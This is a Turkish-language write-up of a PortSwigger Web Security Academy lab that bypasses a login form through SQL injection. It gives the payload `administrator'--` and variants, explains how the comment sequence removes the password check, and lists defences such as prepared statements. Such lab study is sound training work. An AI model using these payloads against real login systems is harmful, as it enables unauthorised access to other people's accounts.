# Lab: SQL injection vulnerability allowing login bypass

**Platform:** PortSwigger Web Security Academy
**Kategori:** SQL Injection
**Zorluk:** Apprentice
**Durum:** Çözüldü

## Hedef

Login fonksiyonundaki SQL injection açığını kullanarak `administrator` kullanıcısı olarak giriş yapmak.

## Keşif

Login formundaki kullanıcı girdisinin SQL sorgusuna doğrudan eklendiği varsayıldı. Tek tırnak (`'`) ile bu test edilebilir.

## Exploit

| Alan | Değer |
|---|---|
| Username | `administrator'--` |
| Password | Herhangi bir değer (ör. `x`) |

Payload çalışmazsa `administrator'-- ` (sonunda boşlukla) ya da `administrator'#` denenebilir.

## Neden Çalıştı

Arka planda sorgunun şuna benzer olduğu varsayılır:

```sql
SELECT * FROM users WHERE username = '<input>' AND password = '<input>'
```

Username olarak `administrator'--` girildiğinde sorgu:

```sql
SELECT * FROM users WHERE username = 'administrator'--' AND password = 'x'
```

`--` yorum satırı başlatır. Şifre kontrolü devre dışı kalır ve sorgu yalnızca `administrator` kullanıcısını arar.

## Sonuç

`administrator` hesabıyla giriş yapıldı.

## Önlem

- Kullanıcı girdisini sorguya doğrudan eklemek yerine parametreli sorgu (prepared statement) kullanılmalı.
- ORM veya güvenli bir veri erişim katmanı tercih edilmeli.
- Hata mesajları kullanıcıya ayrıntılı gösterilmemeli.
- Uygulama veritabanı hesabı en az yetkiyle çalıştırılmalı.

## Kaynak

PortSwigger Web Security Academy, SQL injection lab serisi.
